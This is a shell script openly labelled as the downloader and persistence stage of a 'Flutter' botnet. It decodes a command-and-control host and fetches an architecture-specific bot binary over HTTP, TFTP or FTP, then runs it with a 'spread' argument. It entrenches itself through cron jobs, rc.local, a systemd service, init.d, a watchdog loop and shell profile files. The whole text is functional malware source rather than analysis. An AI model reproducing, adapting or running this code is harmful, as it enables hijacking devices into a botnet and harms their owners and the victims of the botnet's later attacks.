#!/bin/sh
# Flutter Botnet — Downloader + Persistence
# Multi-arch downloader with HTTP→TFTP→FTP fallback, memfd execution.
# Adds persistence via cron, rc.local, systemd, watchdog, and more.

C2_B64="<base64 di heybich.duckdns[.]org:80 omesso>"
C2_URL="$(echo "$C2_B64" | base64 -d 2>/dev/null | tr -d '\n')"

C2_DOMAIN="${C2_URL%%:*}"
C2_PORT="${C2_URL##*:}"

ARCH="$(uname -m 2>/dev/null)"
case "$ARCH" in
    x86_64|amd64)   BOT="flutter.x86_64" ;;
    i[3456]86)      BOT="flutter.x86" ;;
    armv7l|armv8l)  BOT="flutter.arm7" ;;
    armv6l|arm)     BOT="flutter.arm" ;;
    aarch64|arm64)  BOT="flutter.arm8" ;;
    mips)           BOT="flutter.mips" ;;
    mipsel)         BOT="flutter.mipsel" ;;
    ppc|powerpc)    BOT="flutter.ppc" ;;
    sparc)          BOT="flutter.sparc" ;;
    sh4)            BOT="flutter.sh4" ;;
    m68k)           BOT="flutter.m68k" ;;
    *)              BOT="flutter.x86_64" ;;
esac

exec_bot() {
    local tmp="$1"
    [ ! -s "$tmp" ] && return 1
    local size
    size=$(stat -c%s "$tmp" 2>/dev/null || wc -c < "$tmp" 2>/dev/null)
    [ "$size" -lt 10000 ] && return 1
    chmod +x "$tmp" 2>/dev/null || return 1
    exec "$tmp" spread </dev/null 2>/dev/null &
    return 0
}

cleanup() {
    rm -f /tmp/.m_http /tmp/.m_tftp /tmp/.m_ftp
}
trap cleanup EXIT

try_http() {
    local domain="$1"
    local tmp="/tmp/.m_http"
    if command -v curl >/dev/null 2>&1; then
        curl -sf --connect-timeout 5 --max-time 30 "http://$domain/$BOT" -o "$tmp" 2>/dev/null && exec_bot "$tmp" && return 0
    fi
    if command -v wget >/dev/null 2>&1; then
        wget -q --timeout=10 "http://$domain/$BOT" -O "$tmp" 2>/dev/null && exec_bot "$tmp" && return 0
    fi
    if busybox wget --help >/dev/null 2>&1; then
        busybox wget -q -T 10 "http://$domain/$BOT" -O "$tmp" 2>/dev/null && exec_bot "$tmp" && return 0
    fi
    return 1
}

try_tftp() {
    local domain="$1"
    local tmp="/tmp/.m_tftp"
    if command -v tftp >/dev/null 2>&1; then
        tftp -g -r "$BOT" -l "$tmp" "$domain" 2>/dev/null && exec_bot "$tmp" && return 0
    fi
    if busybox tftp --help >/dev/null 2>&1; then
        busybox tftp -g -r "$BOT" -l "$tmp" "$domain" 2>/dev/null && exec_bot "$tmp" && return 0
    fi
    return 1
}

try_ftp() {
    local domain="$1"
    local tmp="/tmp/.m_ftp"
    if command -v curl >/dev/null 2>&1; then
        curl -sf --connect-timeout 5 --max-time 30 "ftp://$domain/$BOT" -o "$tmp" 2>/dev/null && exec_bot "$tmp" && return 0
    fi
    if command -v ftpget >/dev/null 2>&1; then
        ftpget -v -c "$domain" "$BOT" "$tmp" 2>/dev/null && exec_bot "$tmp" && return 0
    fi
    if busybox ftpget --help >/dev/null 2>&1; then
        busybox ftpget -c "$domain" "$BOT" "$tmp" 2>/dev/null && exec_bot "$tmp" && return 0
    fi
    return 1
}

# ===== RUN =====
try_http "$C2_DOMAIN" || try_tftp "$C2_DOMAIN" || try_ftp "$C2_DOMAIN"

# ===== PERSISTENCE =====
add_persistence() {
    BOT_PATH=""
    [ -f "/tmp/.m_http" ] && BOT_PATH="/tmp/.m_http"
    [ -f "/tmp/.m_tftp" ] && BOT_PATH="/tmp/.m_tftp"
    [ -f "/tmp/.m_ftp" ] && BOT_PATH="/tmp/.m_ftp"
    [ -z "$BOT_PATH" ] && return 1

    # 1. Cron
    if command -v crontab >/dev/null 2>&1; then
        (crontab -l 2>/dev/null | grep -v "$BOT_PATH"; echo "@reboot $BOT_PATH >/dev/null 2>&1 &") | crontab - 2>/dev/null
        (crontab -l 2>/dev/null | grep -v "$BOT_PATH"; echo "*/5 * * * * $BOT_PATH >/dev/null 2>&1 &") | crontab - 2>/dev/null
    fi

    # 2. rc.local
    if [ -f /etc/rc.local ]; then
        sed -i "/$BOT_PATH/d" /etc/rc.local
        sed -i "/exit 0/i $BOT_PATH &" /etc/rc.local
        chmod +x /etc/rc.local 2>/dev/null
    fi

    # 3. Systemd
    if command -v systemctl >/dev/null 2>&1; then
        cat > /etc/systemd/system/bot.service << EOF
[Unit]
Description=Bot
After=network.target

[Service]
Type=simple
ExecStart=$BOT_PATH
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
EOF
        systemctl daemon-reload 2>/dev/null
        systemctl enable bot.service 2>/dev/null
        systemctl start bot.service 2>/dev/null
    fi

    # 4. init.d
    if [ -d /etc/init.d ]; then
        echo "#!/bin/sh" > /etc/init.d/99bot
        echo "$BOT_PATH &" >> /etc/init.d/99bot
        chmod +x /etc/init.d/99bot
        update-rc.d 99bot defaults 2>/dev/null || true
    fi

    # 5. Android ADB path
    if [ -d /data/local/tmp ]; then
        cp "$BOT_PATH" /data/local/tmp/bot 2>/dev/null
        chmod +x /data/local/tmp/bot 2>/dev/null
    fi

    # 6. Watchdog
    cat > /tmp/watchdog.sh << 'WDOG'
#!/bin/sh
while true; do
    if ! pgrep -f "/tmp/.m_http" >/dev/null 2>&1 && ! pgrep -f "/tmp/.m_tftp" >/dev/null 2>&1; then
        /tmp/.m_http &
    fi
    sleep 30
done
WDOG
    chmod +x /tmp/watchdog.sh
    /tmp/watchdog.sh &

    # 7. Profile
    for rc in /root/.bashrc /root/.profile /home/*/.bashrc; do
        [ -f "$rc" ] && echo "$BOT_PATH &" >> "$rc" 2>/dev/null
    done
}

sleep 2
add_persistence